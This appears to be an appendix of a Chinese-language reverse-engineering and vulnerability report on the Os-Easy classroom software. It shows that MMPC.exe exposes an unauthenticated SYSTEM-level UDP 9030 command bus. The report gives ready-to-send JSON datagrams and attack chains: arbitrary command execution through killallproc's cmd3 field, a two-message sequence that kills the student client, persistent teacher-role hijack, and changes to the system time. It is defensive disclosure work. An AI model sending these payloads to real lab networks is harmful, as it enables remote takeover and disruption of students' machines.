| 文件 | 作用 |
|---|---|
| `.github/workflows/portcheck.yml`（workflow id `410470642`） | 6 步：checkout → 启 `Student.exe` 并每 5 s 轮询 `netstat` 45–60 s（记录每个端点首次出现秒数）→ 跑探针 → 收 `netstat`/`tasklist`/`Get-NetTCPConnection` 快照 → kill → 上传 artifact |
| `portcheck.py`（约 21 KB） | 解析 `netstat -ano` + `tasklist` 归属；用"连本机 LAN 网卡 IP"判定 `0.0.0.0` vs `127.0.0.1`；手写 WS 握手与帧（mask 由客户端加）；多形态注入矩阵；marker 文件 + ctypes Toolhelp 进程快照双判据 |

**为什么一台机器就能判定绑定地址**：同机另一进程连**本机 LAN 网卡 IP**（不是 127.0.0.1）——
`0.0.0.0` 绑定 → LAN 地址连接成功；`127.0.0.1` 绑定 → LAN 地址连接被拒。LAN IP 由
`socket(AF_INET,SOCK_DGRAM).connect(("8.8.8.8",53))` + `getsockname()` 取得（不实际发包）。

触发方式：
```bash
curl -X POST -H "Authorization: Bearer $GITHUB_PAT" \
  -d '{"ref":"main","inputs":{"proc":"student","wait_seconds":"45","inject":"true"}}' \
  https://api.github.com/repos/NYSkyfox/Os-Easy/actions/workflows/410470642/dispatches
```

踩坑记录：首轮/次轮的 `new_procs` 把探针自己 spawn 的 `tasklist.exe` 当成"新派生进程"而提前 `break`，
导致每个端口只跑到第一个变体；改为 ctypes `CreateToolhelp32Snapshot` 纯内存枚举 + 工具进程排除名单后，
32 个变体全部跑完（第四轮）。

---

## 附录 C：本机监听面全量普查 —— MMPC `UDP 9030` 是通配绑定的无认证 SYSTEM 命令总线

> 起因：用户提出「学生端本地不少是 localhost 回环，会不会存在一个本该回环、实际却绑 `0.0.0.0` 的监听线程」。
> 做法：把探针从「只看 5039/5099」扩展到**全量 TCP + UDP 监听面**，逐端口判定绑定类型，并对可疑端口实测发包。
> 结论：**确实存在**，而且不是普通 IPC —— 是 `MMPC.exe`（Windows 服务、`SYSTEM` 权限）的 **UDP 9030 命令总线**。

### C.1 方法：一次 GitHub Actions 运行 = 一台装好 Os-Easy 的 Windows 机

- workflow `.github/workflows/portcheck.yml`（id `410470642`）新增 `proc` 选项 `mmpc` / `full`；
  `MMPC.exe` 必须以**服务**方式启动（`New-Service -Name OE_MMPC -BinaryPathName '"<path>\MMPC.exe"'`
  + `Start-Service`），否则它脱离 SCM 上下文会立刻自行退出。
- 探针 `portcheck.py` 增加三块能力：
  1. `udp_listener_rows()` —— `netstat -ano` 归属 UDP 行（UDP 没有 `LISTENING` 状态，必须单独按端口聚合），
     地址含 `0.0.0.0`/`[::]` → `UDP-WILDCARD`，含 `127.0.0.1` → `UDP-LOOPBACK-ONLY`，其余 `UDP-IFACE-BOUND`；
     端口命中「设计上应回环」清单且为通配 → 打 `SECURITY: EXPOSED-LOCAL-ONLY`。
  2. `sweep_all_listeners()` —— 对每个 TCP 监听口，从本机分别连 `127.0.0.1:p` 与每个 LAN 网卡 IP:`p`。
     **一台机器即可判定**：`0.0.0.0` 绑定 → LAN 地址连通；`127.0.0.1` 绑定 → LAN 地址被拒。
  3. `probe_mmpc_udp()` —— 直接 `sendto()` 发 JSON 数据报，前后各拍一次进程快照，用「是否多出新进程」作判据。
- 三次成功运行：`42392237879`（首见 MMPC）、`42392814499`（补 UDP 面）、`42393078311`（决定性）。

### C.2 监听面实测结果（run `42393078311`，`Student.exe` + `MMPC.exe` 服务 + `LissHelper.exe`）

Os-Easy 自有监听口一览：

| 传输 | 端点 | 进程 | 绑定类型 | 判定 |
|---|---|---|---|---|
| TCP | `0.0.0.0:5039` | `Student.exe` | WILDCARD | 本机 UI/MultiClient IPC（已排除为教师命令入口，见 §A.3.1） |
| TCP | `0.0.0.0:5099` | `Student.exe` | WILDCARD | 同上 |
| UDP | **`0.0.0.0:9030` + `[::]:9030`** | **`MMPC.exe`（SYSTEM）** | **WILDCARD** | **⚠ 无认证 JSON 命令总线，可内网直连执行命令** |
| UDP | `0.0.0.0:7777` | `Student.exe`（`StudentLogic`） | WILDCARD | **频道扫描接收**：教师 `MainLogic` 每 3 s 广播，学生按 channel 位过滤（已闭合，见 §C.7 与 [`../channelscan/01_FULL_REVERSE.md`](../channelscan/01_FULL_REVERSE.md)） |
| UDP | `0.0.0.0:8045` + `[::]:8045` | `LissHelper.exe` | WILDCARD | 6 条命令，通配绑定，未做发包实测 |
| UDP | `127.0.0.1:8454` | `DeviceControl_x64.exe` | **LOOPBACK-ONLY** | 对照组：**正确地**只绑回环 |

> 对照组很关键：`DeviceControl_x64.exe` 证明这套软件**有能力**正确绑回环 —— 所以 9030/8045 的通配绑定
> 不是「框架默认」的必然结果，而是 MMPC 代码里显式写 `::`/`0.0.0.0` 的选择。

非 Os-Easy 的监听口（`123`/`3389`/`5353`/`5355` 等系统服务）同样存在通配，但那是 Windows 默认行为，本报告不展开。

### C.3 决定性实测：给 UDP 9030 发一条 JSON，`SYSTEM` 服务就替我们拉起任意程序

探针对同一个运行实例，分别经**回环地址**与**本机 LAN 网卡 IP**（`10.1.0.150`）各发三条数据报：

```
[via_loopback] host=127.0.0.1 port=9030
    unknown_type         sent='{"type":"__rea_probe_nonexistent__"}'
        reply_state=timeout/no-reply  new_procs={}
    start-teacher        sent='{"type":"start-teacher"}'
        reply_state=timeout/no-reply  new_procs={2420: 'Teacher.exe'}     ← 拉起成功
    start-teacher-vender sent='{"type":"start-teacher","vender_id":"oseasy.mmc.udp"}'
        reply_state=timeout/no-reply  new_procs={5896: 'Teacher.exe'}     ← 拉起成功
[via_lan] host=10.1.0.150 port=9030
    unknown_type         sent='{"type":"__rea_probe_nonexistent__"}'
        reply_state=timeout/no-reply  new_procs={}
    start-teacher        sent='{"type":"start-teacher"}'
        reply_state=timeout/no-reply  new_procs={7804: 'Teacher.exe'}     ← 从 LAN 地址发包同样执行
    start-teacher-vender sent='{"type":"start-teacher","vender_id":"oseasy.mmc.udp"}'
        reply_state=timeout/no-reply  new_procs={840: 'Teacher.exe'}      ← 同样执行
```

四点结论：
1. **无认证**：数据报里只有 `{"type": ...}`，没有 token / 会话 / 签名 / 时间戳；`vender_id` 加不加都执行。
2. **无来源限制**：从**本机 LAN 网卡 IP** 发出的包同样被接受 —— 等价于「内网另一台机器发来的包」。
3. **可执行真实动作**：`start-teacher` 是 MMPC 19 条命令之一，会以登录用户身份拉起 `Teacher.exe`；
   同理 `killallproc` / `kill-student` / `kill-deviceControl` / `set-time` / `set-teaAndStu-ip` /
   `start-multiclient` / `regedit-broadcast` 全部可达。
4. **fire-and-forget**：服务**不回包**（`timeout/no-reply`），攻击者无需等待确认，也无从被回包暴露。

### C.4 逐跳核实（每跳标注：已证实 / 已推翻 / 未证实）

本轮按用户要求把「LAN → 学生机受控」的每一个跳点单独核实，不再把结论写成一气呵成的攻击链。
下表每行的「状态」指该跳**是否被 REA 静态证据 + 运行时实测同时支撑**。

#### C.4.1 跳点清单

| # | 跳点 | 机制（逐字） | 状态 | 证据 |
|---|---|---|---|---|
| H0 | 攻击者 → 受害机 `:9030` | UDP 数据报，来源地址不限 | **已证实（实测）** | run `42393078311`：从 `10.1.0.150` 发包同样触发 |
| H1 | 收包与解帧 | `FUN_00439ab0(int*ec, uint n)`：`if (!*ec && n && n<0x400) { buf[n+0x168]=0; FUN_00404380(&s, buf+0x168); FUN_00438b70(); }` 尾部重挂 `async_receive_from` | **已证实（REA）** | `ev_a61437ef3916b7fef5649f296bf8ec27c60cac921313327ffd29ba16d832733e`（`0x439ab0`，777 code units / 5 blocks / 6 callees） |
| H2 | `type` 分派 | `FUN_00448880(json,"type")` → `FUN_00447250(json,"type")` → 19× `FUN_0041dc60(type,"<name>")` | **已证实（REA）** | `ev_880d412ceb9cd28b86c70b48676e5d41240e4035351775a68831aa0ea91324a2`（`0x438b70`，28,502 code units / 67 blocks / 64 callees / 47 字符串） |
| H3a | `start-teacher` → 拉起 `Teacher.exe` | `FUN_0043b930()`：`WritePrivateProfileStringW(L"TeaSide",L"Flag",L"1",L"TeaSide.ini")` → `FUN_0043afa0(L"Teacher.exe")`；后者取 `EXPLORER.EXE` 令牌 + `CreateProcessAsUserW(..., lpDesktop=L"winsta0\\default", ...)` | **已证实（REA + 实测）** | `ev_63c7d1d005338d79c9d622479ceae51bfd8b09e1907dc4ef834eed0df5fc1517`（`0x43b930`）；实测 `new_procs={2420:'Teacher.exe'}` |
| H3b | `start-lissNet` → 拼命令行后拉起 | `"x86\\LISSNetInfoSniffer.exe \"" + ip + "\" \"" + mac + "\" \"" + filepath + "\""` → `FUN_0043b3a0(cmdline)`；**值来自 JSON** | **已证实（静态）** | `FUN_0043b3a0` = `ev_c1f6f178438142da37f54d22bc1cdfb318996167c5f77ee7da8c623dbb8258c2`（`0x43b3a0`：`CreateEnvironmentBlock` + `CreateProcessAsUserW(explorerToken, NULL, cmdline, ..., lpDesktop=L"winsta0\\default")`） |
| H3c | `kill-student` / `kill-deviceControl` → 杀进程 | `FUN_00437f80(...)` + `FUN_004413b0(L"Student.exe")`；后者 `CreateToolhelp32Snapshot(2,0)` → `_wcsicmp` 比对镜像名 → `OpenProcess(1,0,pid)`（`1`=`PROCESS_TERMINATE`）→ `TerminateProcess(h,0)` | **已证实（REA）** | `ev_24ba375c80c5220dc8b907ee148a98a3c1bcbb6a95d8df2f2d6457beac494ae4`（`0x4413b0`，1,056 code units / 16 blocks） |
| H3d | `terminal-mac` / `desktop-type` / `idv-terminal-mac` → **回包** | 分支内 `FUN_00430170(ctx+0xf, buffer, sender_endpoint, handler)` = `async_send_to`，把 `MAC` 或 `"vdi"/"non-vdi"` 发回**请求方地址** | **已证实（静态）** | `FUN_00430170` → `FUN_0042ffe0`（`async_send_to` 语义；与接收侧 `FUN_00430010` 成对） |
| H3e | `set-time` → 改系统时间 | `FUN_0043ba00()` 返回非 0 时 `SetLocalTime(&local_144)` | **已证实（静态）** | `outputs/mmpc/decompiled.jsonl` @`0x438b70` |
| H3f | `start-multiclient` | `ctx+0x55 == 0`：仅 `FUN_00439fb0()`（`TerminateProcess` `MultiClient.exe` / `AudioRender.exe` / `ScreenRender.exe` / `Barrage.exe`）；`ctx+0x55 != 0`：拼 `MultiClient.exe <teaIp> <stuIp>` → `FUN_0043b510`（`lpDesktop=L"winsta0\\winlogon"` + `SetTokenInformation(TokenSessionId)`） | **已证实（静态）** | `FUN_0043b510`（3,955 code units）、`FUN_00439fb0`（268 code units） |
| H3g | `set-teaAndStu-ip` | 把 `teaIp`/`stuIp` 写入会话对象的 **`std::string +0x124` / `+0x13c`** 并打日志 `teaIp:%s,stuIp:%s`；`+0x154 != 0`（winlogon 桌面）时额外发 `stop-deamon-multiclient` + 杀渲染进程。**这两个字段即 `start-multiclient` 的命令行参数来源**（消费点 `0x4392dc/0x4392f8` → `MultiClient.exe <teaIp> <stuIp>`）；抓包实测学生端每次 9003 建连后必发 | **已证实（REA）+ 抓包（2026-09-22）** | `ev_9f0869b9…`（分支汇编）、`ev_85715d93…`（`" %s %s"` 格式串） |
| H4 | 学生端按「新教师 IP」外连 | 需要 `ctx+0x49` 影响 Student/StudentLogic 的连接目标 | **已推翻原表述** | 见 §C.4.2 |
| H5 | 攻击者假教师 WS → `cmd=0x0D` → `ShellExecuteW` | 详见附录 A | **已证实（此前的 REA + 静态）** | 见 §A.1/A.2 证据表 |

#### C.4.2 被推翻的一跳：`set-teaAndStu-ip` 不会改变学生端的连接目标

初版把这条链写成：

```
{"type":"set-teaAndStu-ip","teaIp":"<攻击机>"}  → 学生端改连攻击机 → 假教师下发远程命令
```

逐字核实后**不成立**：

1. `set-teaAndStu-ip` 分支只做两件事 —— 把 `teaIp`/`stuIp` 写进 **MMPC 自己的会话对象**（`std::string +0x124`/`+0x13c`，与旧记录 `ctx+0x49/+0x4f` 的对应关系待核），以及打一行日志
   `"teaIp:%s,stuIp:%s"`。**没有任何写配置文件、没有通知 `Student.exe`/`StudentLogic.dll`、没有重启学生端服务。**
2. 这两个字段的**唯一消费点**是 `start-multiclient` 分支：把 `ctx+0x49/+0x4f` 拼成 `MultiClient.exe <teaIp> <stuIp>` 的命令行。
   而 `MultiClient.exe` 与「学生端收教师命令」不是同一个通道（`MultiClient` 是屏幕广播/媒体接收端，见 §A.1 拓扑）。
3. 更关键的是 `start-multiclient` 的 `lpDesktop=L"winsta0\\winlogon"` 分支**只在 `ctx+0x55 != 0`（winlogon 桌面模式）时可达**；
   而对 MMPC 全库做「写 `ctx+0x55`」的扫描，**只有 1 处命中且是读取**（`FUN_00438b70` 内的 `else if (local_3d4[0x55] == 0)`），
   没有找到任何写入点 —— 说明它来自对象构造/配置/终端类型判定（`vdi`/`idv` 场景），**不是 9030 报文能直接设置的**。

⇒ 结论修正：**「9030 → 改教师 IP」这条链不存在。** 9030 真正给攻击者的是：

- **直接动作**（无需第二跳）：`start-teacher`（写 `TeaSide.ini [TeaSide] Flag=1` + 以交互用户身份拉起 `Teacher.exe`）、
  `kill-student` / `kill-deviceControl` / `killallproc`（`TerminateProcess`）、`set-time`（`SetLocalTime`）、
  `start-lissNet`（拼命令行 → `CreateProcessAsUserW`）；
- **信息回传**：`terminal-mac` / `desktop-type` 会把 MAC 与 `vdi/non-vdi` **回包到请求方**（`async_send_to`），
  即攻击者无需登录即可做内网主机指纹。

#### C.4.3 专项核实：「一个 UDP 包能不能让某台学生机退出学生端」

用户提问：在机房随便找一台机器，向任意学生机的 `9030` 发一条指令，那台学生端会不会自动退出？
逐字核实结论：**单发 `kill-student` 不够 —— 会被 3 秒看门狗自动拉起；必须「先关看门狗、再杀」两条报文。**

**(1) 看门狗是否开启取决于角色。** MMPC 构造 `FUN_00435230` 先把 `*(undefined4*)(local_78 + 0x118) = 1;`
（`ctx+0x118` = 「守护学生端」开关）置初值，随后读 `TeaSide.ini` 的 `[TeaSide] Flag` 并**覆盖**该值：

- `Flag == 1`（Teacher Side.）⇒ `ctx+0x118 = 0`，看门狗**关**，`kill-student` 一发即死；
- `Flag != 1`（Student Side.，含文件缺失的默认情况）⇒ `ctx+0x118 = 1`，看门狗**开**，需先 `quit-daemon`。

详见 **§C.8**。

**(2) 看门狗是一个每 3 秒自挂的异步定时器** `FUN_00437df0(ctx)`：
```c
if (*(int*)(ctx + 0x118) != 0) {                 // 守护开关打开
    iVar1 = FUN_00439bc0(L"Student.exe");        // Toolhelp 枚举，找 Student.exe
    if (iVar1 == 0) {                            // 没找到 → 拉起
        FUN_00405b00(local_2c, L"Student.exe");
        FUN_0043b3a0(pWVar2);                    // CreateProcessAsUser(EXPLORER 令牌, winsta0\\default)
        uVar3 = FUN_00438190("STUDENT.EXE");     // 取新 pid
        *(undefined4*)(ctx + 0x588) = uVar3;
        FUN_00415840(L"start path:%s, pid:%d");
        Sleep(5000);
        FUN_00437a40(*(undefined4*)(ctx + 0x588));  // AddProcessPid → 内核驱动保护该 pid
        FUN_0043ac80();
    }
}
...
local_34 = 3;
piVar4 = FUN_0042cf60(local_44, &local_34);      // 3 秒
FUN_0042d8b0(piVar4);                             // expires_after(3s)
FUN_004302c0((void*)(ctx + 0x88), FUN_00430470(local_4c, FUN_00437df0));  // async_wait 自挂
```

**(3) `daemon` / `quit-daemon` 只是这个开关的写入器** `FUN_0043ab00(ctx, v)`：
```c
*(undefined4*)((int)this + 0x118) = param_1;   // daemon → 1；quit-daemon → 0
```
即 `{"type":"daemon"}` 恢复守护、`{"type":"quit-daemon"}` 关闭守护，**本身都不杀进程**。

**(4) `kill-student` 是「先解保护、再杀」两步**：
```c
FUN_00437f80(ctx[0x162]);        // → AntiHelper!DelProcessPid(pid) → IOCTL 0x22A404
FUN_004413b0(L"Student.exe");    // Toolhelp 找 pid → OpenProcess(1) → TerminateProcess(h,0)
```
`AntiHelper.dll`（SHA256 `4472fb7d…`，44,032 B）**只是内核驱动的用户态外壳**，4 个导出全部是
`CreateFileA("\\\\.\\mtpcpt_link")` + `DeviceIoControl`：

| 导出 | 地址 | 动作 |
|---|---|---|
| `AddProcessPid` | `0x10006610` | `DeviceIoControl(h, 0x22A400, &pid, 4, …)` → 加入驱动保护名单 |
| `DelProcessPid` | `0x10006670` | `DeviceIoControl(h, 0x22A404, &pid, 4, …)` → 移出保护名单 |
| `SetProtectDirectory` | `0x10006760` | `QueryDosDeviceW` 规范化路径后交给驱动 |
| `ResetProtectDirectory` | `0x10006710` | 清空保护目录 |

所以 `kill-student` 之所以要先 `DelProcessPid`，正是因为 Student.exe 在驱动的保护名单里（由看门狗用
`AddProcessPid` 加进去），**不解保护直接 `TerminateProcess` 会被驱动拦下**。

**(5) 因此正确的「让某台学生机退出学生端」报文序列是两条：**
```
① {"type":"quit-daemon"}    → ctx+0x118 = 0，3 秒定时器不再拉起 Student.exe
② {"type":"kill-student"}   → DelProcessPid(解驱动保护) + TerminateProcess("Student.exe")
```
两条都是 `sendto()` 一次 UDP、无需回包、无需认证。只发 ② 的话，最迟 ~3–8 秒后 Student.exe 会被
`FUN_00437df0` 重新拉起（并再次被驱动保护）—— **前提是该机处于 `Flag != 1` 的学生端身份**；
若该机已被 `start-teacher` 改成教师端（§C.8），则只发 ② 即可。

**(6) 更粗暴的一条**：`{"type":"quit"}` → `FUN_00444170(ctx)` → `FUN_0042c560(ctx+8)`：
`LOCK` 置 `+0x1c/+0x20` 两个标志 + `PostQueuedCompletionStatus(...)` = **`io_context::stop()`**，
即 MMPC 自身的异步循环停摆（服务不再处理任何 9030 报文）。这是对管理服务的 DoS，但**不等价于关学生端**。

#### C.4.4 修正后的两条可用链

**链 A（最短、已完整证实，含 SYSTEM 任意命令执行）：LAN 任意主机 → UDP 9030 → MMPC(SYSTEM)**

```
攻击者(内网任意主机)
 └─UDP→ 受害机:9030  {"type":"killallproc","cmd3":"<任意命令>"}
        ⇒ MMPC 把 cmd3 写入 kill3.bat 并用 CreateProcessW 执行
        ⇒ 以 nt authority\system 身份运行（已实测，见 §C.10.7）
 └─UDP→ 受害机:9030  {"type":"start-teacher"}        // 写 TeaSide.ini Flag=1 + 起 Teacher.exe
 └─UDP→ 受害机:9030  {"type":"kill-student"}         // 解驱动保护 + TerminateProcess
 └─UDP→ 受害机:9030  {"type":"set-time","time":...}  // SetLocalTime
```
该链**每一跳都有 REA 证据；`killallproc` 与 `start-teacher` 另有运行时实测**（H0/H1/H2/H3a/H3c/H3e + §C.10.7）。
危害面：任意内网主机可在**全班学生机上以 SYSTEM 权限执行任意命令**、互踢进程、改系统时间、把学生端变成「教师端」。
注：`start-teacher` 会写 `TeaSide.ini` 的 `Flag=1`，这是**持久化副作用**（下次启动仍按教师端行为），需单独评估。

**链 B（完整 RCE，但**不**经过 9030）：冒充教师**

```
攻击者 ⇄ 受害机:教师WS端口
   前提：攻击者位于「学生端配置的教师 IP」位置（二层冒充 / 或已改配置）
   攻击者作为 WS 服务端，收学生端连接 → 发 [len][0x0D][JSON{Path,Para,Tag}]
   ⇒ Student.exe → systemoper!SYS_RunCommand/SYS_RunProcess → ShellExecuteW（当前登录用户）
```
此链与 9030 无关，附录 A 已完整证实；**它需要「位置」而不只是「可达」**，因此难度高于链 A。

### C.5 静态闭合（为什么这是设计缺陷而不是配置问题）

| 结论 | 证据 |
|---|---|
| 端口硬编码 9030 | `FUN_00435230`：`uVar9 = 0x2346`（唯一使用该常量的函数） |
| endpoint 族 = **AF_INET6** | `FUN_00444ab0()` → `FUN_0040fb80(x, 0x17)`，`0x17` = 23 = AF_INET6 |
| 地址字段写 **0**（通配） | `FUN_004359e0()`：v6 分支把 `+4` 起 16 字节全清 0 → `::`；v4 分支写 0 → `0.0.0.0`。**两条分支都没有 `127.0.0.1`** |
| 是 **UDP** 而非 TCP | `FUN_00430010(sock, buffer, sender_endpoint, handler)` 第 3 参数为 `sender_endpoint` = `async_receive_from` 签名；`FUN_004304b0(buf, ptr, n)` 造 `min(n,0x400)` 的 `mutable_buffer`；`FUN_00439ab0` 在回调尾部**重新挂接收**（数据报循环）。运行时只有 UDP 9030，无 TCP 9030 |
| 不校验来源 | `FUN_00439ab0` 只判 `error_code` 与 `n`，**完全没有读取 `sender_endpoint`** |
| 不校验 `vender_id` | 分派器 `FUN_00438b70` 只做 `FUN_00448880(json,"type")` + `FUN_00447250(json,"type")`；`vender_id`/`oseasy.mmc.udp` 的唯一引用在 `FUN_0043a660`（MMPC 自己**发**包时构造 `{"vender_id":"oseasy.mmc.udp","id":"stop-deamon-multiclient","stop":N}`），从未在校验路径出现 |
| 19 条命令 | `FUN_00438b70` 逐个 `FUN_0041dc60(type, "...")` 比较：`npd-auto`/`quit-daemon`/`daemon`/`multi-config`/`vdi`/`quit`/`uninstall`/`start-teacher`/`killallproc`/`set-teaAndStu-ip`/`start-multiclient`/`regedit-broadcast`/`desktop-type`/`terminal-mac`/`idv-terminal-mac`/`set-time`/`kill-deviceControl`/`kill-student`/`start-lissNet` |

> 附带修正：`reports/mmpc/01_FULL_REVERSE.md` 原先写「TCP 9030 + 长度前缀/行协议」，
> 已在 2026-11-08 按实测与上述静态证据改正为 **UDP 数据报 + JSON**，并把遗留未知项 #10/#11 标记为已闭合。

### C.6 证据表（本轮新增）

| 事实 | 方法 | 证据 / 产物 |
|---|---|---|
| MMPC 运行时只绑 UDP 9030（无 TCP） | 9 次 `netstat -ano` 快照 + `Get-NetUDPEndpoint` | `/tmp/oe6/`、`/tmp/oe8/` 的 `netstat_*.txt`、`udp_endpoints.txt` |
| `UDP 0.0.0.0:9030` / `UDP [::]:9030` 属 pid=MMPC | `netstat`+`Get-Process` 关联 | `report.txt` §UDP endpoints |
| 从 LAN IP 发 `{"type":"start-teacher"}` → 新 `Teacher.exe` | `sendto` + ctypes Toolhelp 前后快照差分 | `report.json` → `mmpc_probe.via_lan.attempts[*].new_procs` |
| `vender_id` 非校验字段 | 静态：唯一 xref 在 `FUN_0043a660`（发包侧） | `outputs/mmpc/string_xrefs.jsonl`：`0x46c124`→`0x43a6b4`、`0x46c130`→`0x43a69f` |
| 18 条命令名字面量 | 静态：`FUN_00438b70` 伪代码 | `outputs/mmpc/decompiled.jsonl` @`0x438b70` |
| `async_receive_from` 判据 | 静态：`FUN_00430010`/`FUN_00430420`/`FUN_004304b0`/`FUN_00439ab0` | `outputs/mmpc/decompiled.jsonl` @`0x430010`/`0x430420`/`0x4304b0`/`0x439ab0` |
| `start-teacher` 写 `TeaSide.ini [TeaSide] Flag=1` 并拉起 `Teacher.exe` | REA `analyze_function @0x43b930` | `ev_63c7d1d005338d79c9d622479ceae51bfd8b09e1907dc4ef834eed0df5fc1517` |
| `CreateProcessAsUserW` 到 `winsta0\default`（EXPLORER 令牌 + 环境块） | REA `analyze_function @0x43b3a0` | `ev_c1f6f178438142da37f54d22bc1cdfb318996167c5f77ee7da8c623dbb8258c2` |
| 按镜像名 `TerminateProcess`（`OpenProcess(1,...)`） | REA `analyze_function @0x4413b0` | `ev_24ba375c80c5220dc8b907ee148a98a3c1bcbb6a95d8df2f2d6457beac494ae4` |
| 19 条命令分派器完整体 | REA `analyze_function @0x438b70` | `ev_880d412ceb9cd28b86c70b48676e5d41240e4035351775a68831aa0ea91324a2` |
| 数据报接收回调完整体 | REA `analyze_function @0x439ab0` | `ev_a61437ef3916b7fef5649f296bf8ec27c60cac921313327ffd29ba16d832733e` |
| 学生端 3 秒看门狗 + `ctx+0x118` 开关 | REA `batch_decompile @0x437df0/0x43ab00/0x439bc0` | `ev_9a61d5fe39a41bbed71f5e92000ef1e2a298185de8e0df99d8f92ccc7acab52d` |
| `AntiHelper.dll` 4 个导出全是 `mtpcpt_link` 的 IOCTL 外壳 | REA `inspect_native_exports` + `batch_decompile` | `ev_083f3fd66c896e7165b1c99944509d73dda523eb8a21a250c2d676e23a65c3de`、`ev_a8ce2fe1f18a71a298fb6af39d7330dac1e09cca821d3f2f8b1d534036392b74` |

### C.7 未完成 / 待核实

| # | 项 | 说明 |
|---|---|---|
| 1 | ~~`Student.exe` 的 `UDP 0.0.0.0:7777` 归属~~ | ✅ **已闭合**：`7777` = 配置键 `ChannleScanPort`（运行时读取，故 `0x1E61` 零命中）；学生 `StudentLogic!FUN_1001bac0` bind `0.0.0.0:7777` 接收教师频道广播，详见 [`../channelscan/01_FULL_REVERSE.md`](../channelscan/01_FULL_REVERSE.md) |
| 2 | `LissHelper.exe` `UDP 8045` 通配是否也可无认证驱动 | 已有 6 条命令的静态分析（`reports/others/03_LISSHELPER_REVERSE.md`），但**未做发包实测** |
| 3 | ~~`set-teaAndStu-ip` 的完整字段与副作用~~ | **已闭合（§C.4.2）**：字段仅 `teaIp`/`stuIp`，只写 `ctx+0x49/+0x4f` 与日志；**不写配置、不通知学生端、不改变连接目标**。原先「改教师 IP」的利用链已推翻 |
| 4 | ~~`killallproc` 的逐字行为~~ | ✅ **已闭合（§C.10）**：`FUN_0043a010` 逐字追踪完成；`cmd1`→`kill1.bat`、`cmd3`→`kill3.bat`，且两串的正常内容已逐字确定（见 §C.10 ②/③） |
| 5 | `start-teacher` 的持久化副作用 | 写 `TeaSide.ini [TeaSide] Flag=1` 后，学生机下次启动是否仍按教师端行为、如何恢复，未验证 |
| 6 | `ctx+0x55`（winlogon 桌面模式标志）的来源 | 全 MMPC 扫描「写 `ctx+0x55`」仅命中 1 处且是读取；需回溯对象构造/配置读取，确认普通机房是否恒为 0 |
| 7 | 防火墙是否放行 9030 | 本次 runner 上服务首次启动默认放行（服务安装时系统未弹规则），真实部署机需核对 `netsh advfirewall` |

### C.8 `TeaSide.ini` / `[TeaSide] Flag` —— MMPC 的「本机是不是教师端」判据（本轮新增）

用户提示「teaside、teaflag 好像与 MMPC 判断当前是否为教师端有关」。核实结果：**成立，但字符串名不是
`TeaFlag`** —— 全样本搜索 `TeaFlag` 零命中；真实形态是 `TeaSide.ini` 的 `[TeaSide]` 节，键为 `Flag`
与 `WaitSeconds`。

#### C.8.1 文件位置

`FUN_00405b00(name)` = `GetModuleFileNameW(NULL, buf, 0x104)` → `FUN_0040a500(buf, '\\')` 截断到最后一个
反斜杠 → `+2` 处写 `0`（保留 `\\`）→ 追加 `name`。
⇒ **`TeaSide.ini` 就在 `MMPC.exe` 同目录**（安装目录）。同一构造函数里还构造了
`\\\\.\\Global\\com.morningcloud.tcloud.multimedia`（`FUN_00439b60` 探测该设备是否存在，
存在则循环 5 次取 VDI 终端 MAC，日志 `GetVdiTerminalMac count:%d, retmac:%s`）。

#### C.8.2 读取点：全程序只有一处，且在启动时

`xrefs @0x46B0C0`（`"Flag"` 字面量）→ **唯一引用 `0x435397`**，落在构造函数 `FUN_00435230` 内。
（`"TeaSide"` 节名 `0x46B0CC`、文件名字面量 `0x46B0A8` 也都在同一函数内被使用。）

```c
*(undefined4 *)(this + 0x118) = 1;                                   // 先把「守护」置默认 1
FUN_00404380((void *)(this + 0x56c), &DAT_0046b0a0);
...
local_90 = FUN_00405b00(local_5c, L"TeaSide.ini");
pWVar4   = (LPCWSTR)FUN_00407db0(local_90);
local_98 = GetPrivateProfileIntW(L"TeaSide", L"Flag", 0, pWVar4);     // ← 角色判据，缺省 0
local_94 = FUN_00405b00(local_74, L"TeaSide.ini");
local_88 = GetPrivateProfileIntW(L"TeaSide", L"WaitSeconds", 0, pWVar4);  // ← 第二个键
if (local_98 == 1) {
    FUN_00415720("Teacher Side.");
    *(undefined4 *)(this + 0x118) = 0;      // 教师端：不守护 Student.exe
    *(undefined4 *)(this + 0x11c) = 0;      //           不打开 AntiFunc
}
else {
    FUN_00415720("Student Side.");
    *(undefined4 *)(this + 0x118) = 1;      // 学生端：守护 Student.exe
    FUN_0043a7b0(this);                      //           打开 AntiFunc
}
```

⇒ **`[TeaSide] Flag == 1` ⇔ 本机被 MMPC 认定为「教师端」**；`0` / 缺失（默认）⇔ 学生端。
`GetPrivateProfileIntW` 的缺省值就是 `0`，所以**没有该文件/该键时行为等同学生端**。

#### C.8.3 两种身份下的行为差异（这是本条的实质影响）

| 项 | `Flag==1`（Teacher Side.） | `Flag!=1`（Student Side.，默认） |
|---|---|---|
| `ctx+0x118`（守护开关） | **0** —— 3 秒定时器 `FUN_00437df0` 的 `if (ctx+0x118 != 0)` 不成立，**不会拉起/保护 `Student.exe`** | **1** —— 每 3 秒检查 `Student.exe`，缺失即 `FUN_0043b3a0` 拉起 + `AddProcessPid` 交给内核驱动保护 |
| `ctx+0x11c`（AntiFunc 标志） | 0 | 1 |
| `FUN_0043a7b0`（AntiFunc） | **不调用** | 调用：日志 `"Open AntiFunc..!"` → `AddProcessPid(GetCurrentProcessId())`（**让驱动保护 MMPC 自身**）→ `FUN_0043ae20(安装目录)` = `AntiHelper!SetProtectDirectory(<MMPC 安装目录>)`（`DAT_0046b224` 是空宽串，`FUN_00405b00(L"")` 得到安装目录）→ `ctx+0x11c = 1` |

由 `FUN_00437df0` 的条件 `if ((ctx+0x118 != 0) && (ctx+0x11c == 0)) FUN_0043a7b0(...)` /
`if ((ctx+0x118 == 0) && (ctx+0x11c != 0)) FUN_00437d10(...)` 可知：两个标志分别代表「守护学生端」
与「AntiFunc 已开启」，定时器负责让二者保持一致。

**⇒ 对上一轮结论的修正**：不是「看门狗无条件默认开启」，而是
**初值 1 → 被 `[TeaSide] Flag` 覆盖 → 只有学生端身份才是 1**。因此在**教师端**机器上，
`{"type":"kill-student"}` **一发即可**且不会自动重启。

#### C.8.4 谁会写这个 Flag（角色是可被改写的）

| 写入方 | 位置 | 写法 | 语义 |
|---|---|---|---|
| `MMPC.exe` | `FUN_0043b930`（`start-teacher` 命令体） | `WritePrivateProfileStringW(L"TeaSide", L"Flag", L"1", TeaSide.ini)` 后 `FUN_0043afa0(L"Teacher.exe")` | 被 9030 一条 UDP 报文触发 ⇒ **持久化角色劫持**：写入后重启 MMPC 服务/重启机器，那台"学生机"就以 `Teacher Side.` 身份运行 |
